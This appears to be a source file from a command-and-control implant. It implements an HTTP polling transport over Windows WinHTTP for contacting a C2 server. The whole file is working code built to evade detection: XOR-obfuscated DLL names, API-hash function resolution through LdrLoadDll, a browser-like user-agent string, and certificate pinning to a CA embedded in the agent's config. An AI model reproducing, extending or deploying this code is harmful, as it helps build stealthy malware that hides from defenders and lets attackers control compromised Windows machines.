/*
 * transport_winhttp.c — HTTP-poll transport over native Windows WinHTTP.
 *
 * WinHTTP owns the HTTP/1.1 exchange, redirects, and proxy selection. The DLL
 * is loaded through ntdll's LdrLoadDll and exports come from the PE export
 * table. The embedded C2 CA replaces the Windows certificate store as the trust
 * anchor: WinHTTP is told to accept an unknown CA and the peer chain is then
 * verified against that CA with the vendored X.509 parser. Select with
 * TRANSPORT=winhttp.
 */

#define WIN32_LEAN_AND_MEAN

#include "http_poll.h"

#include "../platform/windows/api_hash.h"
#include "../platform/windows/ndll.h"

#include <windows.h>
#include <winhttp.h>

#define C2_WIN_API_NO_MACROS
#include "../platform/windows/api.h"

#include "mbedtls/x509_crt.h"

#include <stdatomic.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

typedef HINTERNET(WINAPI *winhttp_open_fn)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR,
                                           DWORD);
typedef HINTERNET(WINAPI *winhttp_connect_fn)(HINTERNET, LPCWSTR, INTERNET_PORT,
                                              DWORD);
typedef HINTERNET(WINAPI *winhttp_open_request_fn)(HINTERNET, LPCWSTR, LPCWSTR,
                                                   LPCWSTR, LPCWSTR, LPCWSTR *,
                                                   DWORD);
typedef BOOL(WINAPI *winhttp_add_request_headers_fn)(HINTERNET, LPCWSTR, DWORD,
                                                     DWORD);
typedef BOOL(WINAPI *winhttp_send_request_fn)(HINTERNET, LPCWSTR, DWORD, LPVOID,
                                              DWORD, DWORD, DWORD_PTR);
typedef BOOL(WINAPI *winhttp_receive_response_fn)(HINTERNET, LPVOID);
typedef BOOL(WINAPI *winhttp_query_headers_fn)(HINTERNET, DWORD, LPCWSTR,
                                               LPVOID, LPDWORD, LPDWORD);
typedef BOOL(WINAPI *winhttp_read_data_fn)(HINTERNET, LPVOID, DWORD, LPDWORD);
typedef BOOL(WINAPI *winhttp_set_timeouts_fn)(HINTERNET, int, int, int, int);
typedef BOOL(WINAPI *winhttp_set_option_fn)(HINTERNET, DWORD, LPVOID, DWORD);
typedef BOOL(WINAPI *winhttp_query_option_fn)(HINTERNET, DWORD, LPVOID,
                                              LPDWORD);
typedef BOOL(WINAPI *winhttp_close_handle_fn)(HINTERNET);
typedef BOOL(WINAPI *winhttp_crack_url_fn)(LPCWSTR, DWORD, DWORD,
                                           LPURL_COMPONENTS);

typedef struct {
  void *module;
  winhttp_open_fn open;
  winhttp_connect_fn connect;
  winhttp_open_request_fn open_request;
  winhttp_add_request_headers_fn add_request_headers;
  winhttp_send_request_fn send_request;
  winhttp_receive_response_fn receive_response;
  winhttp_query_headers_fn query_headers;
  winhttp_read_data_fn read_data;
  winhttp_set_timeouts_fn set_timeouts;
  winhttp_set_option_fn set_option;
  winhttp_query_option_fn query_option;
  winhttp_close_handle_fn close_handle;
  winhttp_crack_url_fn crack_url;
} winhttp_api;

static const uint8_t winhttp_name[] = {0x2d, 0x33, 0x34, 0x32, 0x2e, 0x2e,
                                       0x2a, 0x74, 0x3e, 0x36, 0x36};
static const uint8_t crypt32_name[] = {0x39, 0x28, 0x23, 0x2a, 0x2e, 0x69,
                                       0x68, 0x74, 0x3e, 0x36, 0x36};

static int winhttp_load(winhttp_api *api) {
  if (api == NULL)
    return -1;
  memset(api, 0, sizeof(*api));
  api->module = c2_win_module_load_xor(C2_HASH_MOD_WINHTTP, winhttp_name,
                                       sizeof(winhttp_name), 0x5a);
  if (api->module == NULL)
    return -1;

  int ok = 1;
#define LOAD_WINHTTP(field, name)                                              \
  do {                                                                         \
    api->field = c2_win_module_symbol_hash(api->module, name, 0);              \
    ok = ok && api->field != NULL;                                             \
  } while (0)

  LOAD_WINHTTP(open, C2_HASH_WINHTTPOPEN);
  LOAD_WINHTTP(connect, C2_HASH_WINHTTPCONNECT);
  LOAD_WINHTTP(open_request, C2_HASH_WINHTTPOPENREQUEST);
  LOAD_WINHTTP(add_request_headers, C2_HASH_WINHTTPADDREQUESTHEADERS);
  LOAD_WINHTTP(send_request, C2_HASH_WINHTTPSENDREQUEST);
  LOAD_WINHTTP(receive_response, C2_HASH_WINHTTPRECEIVERESPONSE);
  LOAD_WINHTTP(query_headers, C2_HASH_WINHTTPQUERYHEADERS);
  LOAD_WINHTTP(read_data, C2_HASH_WINHTTPREADDATA);
  LOAD_WINHTTP(set_timeouts, C2_HASH_WINHTTPSETTIMEOUTS);
  LOAD_WINHTTP(set_option, C2_HASH_WINHTTPSETOPTION);
  LOAD_WINHTTP(query_option, C2_HASH_WINHTTPQUERYOPTION);
  LOAD_WINHTTP(close_handle, C2_HASH_WINHTTPCLOSEHANDLE);
  LOAD_WINHTTP(crack_url, C2_HASH_WINHTTPCRACKURL);
#undef LOAD_WINHTTP
  if (!ok) {
    memset(api, 0, sizeof(*api));
    return -1;
  }
  return 0;
}

static winhttp_api g_api;
static atomic_int g_api_state; /* 0 unset, 1 ready, -1 failed */
static atomic_flag g_api_lock = ATOMIC_FLAG_INIT;

/*
 * WinHTTP starts helper threads inside its own modules (webio, schannel) and
 * schedules their unload itself. LdrUnloadDll would free that code underneath
 * a running helper, so the module and its exports stay resident for the life of
 * the process and are resolved once.
 */
static const winhttp_api *winhttp_get(void) {
  int state = atomic_load_explicit(&g_api_state, memory_order_acquire);
  if (state == 0) {
    while (atomic_flag_test_and_set_explicit(&g_api_lock, memory_order_acquire))
      ;
    state = atomic_load_explicit(&g_api_state, memory_order_relaxed);
    if (state == 0) {
      state = winhttp_load(&g_api) == 0 ? 1 : -1;
      atomic_store_explicit(&g_api_state, state, memory_order_release);
    }
    atomic_flag_clear_explicit(&g_api_lock, memory_order_release);
  }
  return state == 1 ? &g_api : NULL;
}

typedef BOOL(WINAPI *cert_free_context_fn)(PCCERT_CONTEXT);

static cert_free_context_fn cert_free_context(void) {
  static cert_free_context_fn fn;
  static atomic_flag lock = ATOMIC_FLAG_INIT;
  static atomic_int ready;
  if (!atomic_load_explicit(&ready, memory_order_acquire)) {
    while (atomic_flag_test_and_set_explicit(&lock, memory_order_acquire))
      ;
    if (!atomic_load_explicit(&ready, memory_order_relaxed)) {
      void *module = c2_win_module_load_xor(C2_HASH_MOD_CRYPT32, crypt32_name,
                                            sizeof(crypt32_name), 0x5a);
      if (module != NULL)
        fn = (cert_free_context_fn)c2_win_module_symbol_hash(
            module, C2_HASH_CERTFREECERTIFICATECONTEXT, 0);
      atomic_store_explicit(&ready, 1, memory_order_release);
    }
    atomic_flag_clear_explicit(&lock, memory_order_release);
  }
  return fn;
}

static wchar_t *utf8_to_wide(const char *s) {
  if (s == NULL)
    return NULL;
  int n = c2_wa.multi_byte_to_wide_char(CP_UTF8, 0, s, -1, NULL, 0);
  if (n <= 0)
    return NULL;
  wchar_t *out = (wchar_t *)calloc((size_t)n, sizeof(wchar_t));
  if (out == NULL)
    return NULL;
  if (c2_wa.multi_byte_to_wide_char(CP_UTF8, 0, s, -1, out, n) != n) {
    free(out);
    return NULL;
  }
  return out;
}

/* WinHTTP takes one header block, not an array. */
static wchar_t *build_headers(const char *const *headers, size_t count) {
  size_t len = 1;
  for (size_t i = 0; i < count; i++) {
    if (headers[i] == NULL)
      continue;
    len += strlen(headers[i]) + 2;
  }
  char *raw = (char *)malloc(len);
  if (raw == NULL)
    return NULL;
  size_t off = 0;
  for (size_t i = 0; i < count; i++) {
    if (headers[i] == NULL)
      continue;
    size_t n = strlen(headers[i]);
    memcpy(raw + off, headers[i], n);
    off += n;
    raw[off++] = '\r';
    raw[off++] = '\n';
  }
  raw[off] = '\0';
  wchar_t *wide = utf8_to_wide(raw);
  free(raw);
  return wide;
}

static c2_status crack_url(const winhttp_api *api, const wchar_t *url,
                           wchar_t *host, size_t host_cap, wchar_t *path,
                           size_t path_cap, INTERNET_PORT *port, int *secure) {
  URL_COMPONENTS probe;
  memset(&probe, 0, sizeof(probe));
  probe.dwStructSize = sizeof(probe);
  probe.dwHostNameLength = (DWORD)-1;
  probe.dwUrlPathLength = (DWORD)-1;
  probe.dwExtraInfoLength = (DWORD)-1;
  if (!api->crack_url(url, 0, 0, &probe))
    return C2_ERR_UNSUPPORTED;

  DWORD host_len = probe.dwHostNameLength;
  DWORD path_len = probe.dwUrlPathLength + probe.dwExtraInfoLength;
  if (host_len == 0 || host_len >= host_cap || path_len >= path_cap)
    return C2_ERR_OVERFLOW;

  URL_COMPONENTS uc;
  memset(&uc, 0, sizeof(uc));
  uc.dwStructSize = sizeof(uc);
  uc.lpszHostName = host;
  uc.dwHostNameLength = (DWORD)host_cap;
  uc.lpszUrlPath = path;
  uc.dwUrlPathLength = (DWORD)path_cap;
  if (!api->crack_url(url, 0, 0, &uc))
    return C2_ERR_UNSUPPORTED;

  if (uc.nScheme == INTERNET_SCHEME_HTTPS)
    *secure = 1;
  else if (uc.nScheme == INTERNET_SCHEME_HTTP)
    *secure = 0;
  else
    return C2_ERR_UNSUPPORTED;
  *port = uc.nPort;
  return C2_OK;
}

/*
 * Verify the peer certificate against the CA baked into the agent config. Only
 * SECURITY_FLAG_IGNORE_UNKNOWN_CA is relaxed on the request, so WinHTTP still
 * enforces the host name, the validity window and the key usage.
 */
static int winhttp_verify_peer(const winhttp_api *api, HINTERNET request,
                               const c2_str *ca_pem) {
  PCCERT_CONTEXT cert = NULL;
  DWORD len = (DWORD)sizeof(cert);
  if (!api->query_option(request, WINHTTP_OPTION_SERVER_CERT_CONTEXT, &cert,
                         &len) ||
      cert == NULL)
    return -1;

  /* mbedtls_x509_crt_parse only recognises PEM when the buffer ends in a NUL;
   * the config stores the CA as a counted slice. */
  unsigned char *pem = (unsigned char *)malloc(ca_pem->len + 1);
  if (pem == NULL) {
    cert_free_context_fn free_cert = cert_free_context();
    if (free_cert != NULL)
      free_cert(cert);
    return -1;
  }
  memcpy(pem, ca_pem->ptr, ca_pem->len);
  pem[ca_pem->len] = '\0';

  int trusted = -1;
  mbedtls_x509_crt ca;
  mbedtls_x509_crt leaf;
  mbedtls_x509_crt_init(&ca);
  mbedtls_x509_crt_init(&leaf);
  if (mbedtls_x509_crt_parse(&ca, pem, ca_pem->len + 1) == 0 &&
      mbedtls_x509_crt_parse_der(&leaf, cert->pbCertEncoded,
                                 cert->cbCertEncoded) == 0) {
    uint32_t flags = 0;
    if (mbedtls_x509_crt_verify(&leaf, &ca, NULL, NULL, &flags, NULL, NULL) ==
        0)
      trusted = 0;
  }
  mbedtls_x509_crt_free(&leaf);
  mbedtls_x509_crt_free(&ca);
  free(pem);

  cert_free_context_fn free_cert = cert_free_context();
  if (free_cert != NULL)
    free_cert(cert);
  return trusted;
}

c2_status hp_http_perform(const hp_http_request *req) {
  if (req == NULL || req->url == NULL || req->method == NULL ||
      req->resp == NULL || req->resp_len == NULL || req->status == NULL)
    return C2_ERR_ARG;
  if (req->body_len > 0 && req->body == NULL)
    return C2_ERR_ARG;
  if (req->body_len > UINT32_MAX)
    return C2_ERR_OVERFLOW;
  *req->resp_len = 0;
  *req->status = 0;

  const winhttp_api *api = winhttp_get();
  if (api == NULL)
    return C2_ERR_UNSUPPORTED;

  wchar_t *url = utf8_to_wide(req->url);
  wchar_t *method = utf8_to_wide(req->method);
  if (url == NULL || method == NULL) {
    free(url);
    free(method);
    return C2_ERR_NOMEM;
  }

  wchar_t host[256], path[4096];
  INTERNET_PORT port = 0;
  int secure = 0;
  c2_status st = crack_url(api, url, host, sizeof(host) / sizeof(host[0]), path,
                           sizeof(path) / sizeof(path[0]), &port, &secure);
  free(url);
  if (st != C2_OK) {
    free(method);
    return st;
  }
  int pinned = secure && req->ca_pem != NULL && req->ca_pem->ptr != NULL &&
               req->ca_pem->len > 0;

  HINTERNET session =
      api->open(L"Mozilla/5.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
  if (session == NULL) {
    free(method);
    return C2_ERR_IO;
  }
  int timeout_ms = req->timeout_s > 0 ? (int)(req->timeout_s * 1000) : 30000;
  if (timeout_ms < 1000)
    timeout_ms = 1000;
  (void)api->set_timeouts(session, timeout_ms, timeout_ms, timeout_ms,
                          timeout_ms);

  HINTERNET connect = api->connect(session, host, port, 0);
  if (connect == NULL) {
    api->close_handle(session);
    free(method);
    return C2_ERR_IO;
  }

  DWORD flags = secure ? WINHTTP_FLAG_SECURE : 0;
  HINTERNET request =
      api->open_request(connect, method, path, NULL, WINHTTP_NO_REFERER,
                        WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
  if (request == NULL) {
    api->close_handle(connect);
    api->close_handle(session);
    free(method);
    return C2_ERR_IO;
  }
  free(method);

  if (pinned) {
    DWORD security = SECURITY_FLAG_IGNORE_UNKNOWN_CA;
    if (!api->set_option(request, WINHTTP_OPTION_SECURITY_FLAGS, &security,
                         sizeof(security))) {
      api->close_handle(request);
      api->close_handle(connect);
      api->close_handle(session);
      return C2_ERR_IO;
    }
  }

  wchar_t *headers = build_headers(req->headers, req->header_count);
  if (headers != NULL && headers[0] != L'\0') {
    (void)api->add_request_headers(request, headers, (DWORD)-1L,
                                   WINHTTP_ADDREQ_FLAG_ADD |
                                       WINHTTP_ADDREQ_FLAG_REPLACE);
  }
  free(headers);

  BOOL ok = api->send_request(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                              req->body_len != 0 ? (LPVOID)req->body
                                                 : WINHTTP_NO_REQUEST_DATA,
                              (DWORD)req->body_len, (DWORD)req->body_len, 0);
  if (ok)
    ok = api->receive_response(request, NULL);
  if (!ok) {
    api->close_handle(request);
    api->close_handle(connect);
    api->close_handle(session);
    return C2_ERR_IO;
  }

  if (pinned && winhttp_verify_peer(api, request, req->ca_pem) != 0) {
    api->close_handle(request);
    api->close_handle(connect);
    api->close_handle(session);
    return C2_ERR_AUTH;
  }

  DWORD status = 0;
  DWORD status_len = sizeof(status);
  if (!api->query_headers(request,
                          WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                          WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_len,
                          WINHTTP_NO_HEADER_INDEX)) {
    api->close_handle(request);
    api->close_handle(connect);
    api->close_handle(session);
    return C2_ERR_IO;
  }
  *req->status = (long)status;

  size_t used = 0;
  c2_status read_status = C2_OK;
  for (;;) {
    DWORD got = 0;
    if (!api->read_data(request, req->resp + used,
                        (DWORD)(req->resp_cap - used), &got)) {
      read_status = C2_ERR_IO;
      break;
    }
    if (got == 0)
      break;
    if ((size_t)got > req->resp_cap - used) {
      read_status = C2_ERR_NOMEM;
      break;
    }
    used += got;
    if (used == req->resp_cap)
      break; /* a longer body does not fit the caller's buffer */
  }
  *req->resp_len = used;

  api->close_handle(request);
  api->close_handle(connect);
  api->close_handle(session);
  return read_status;
}

const char *c2_transport_name(void) {
  return "winhttp";
}
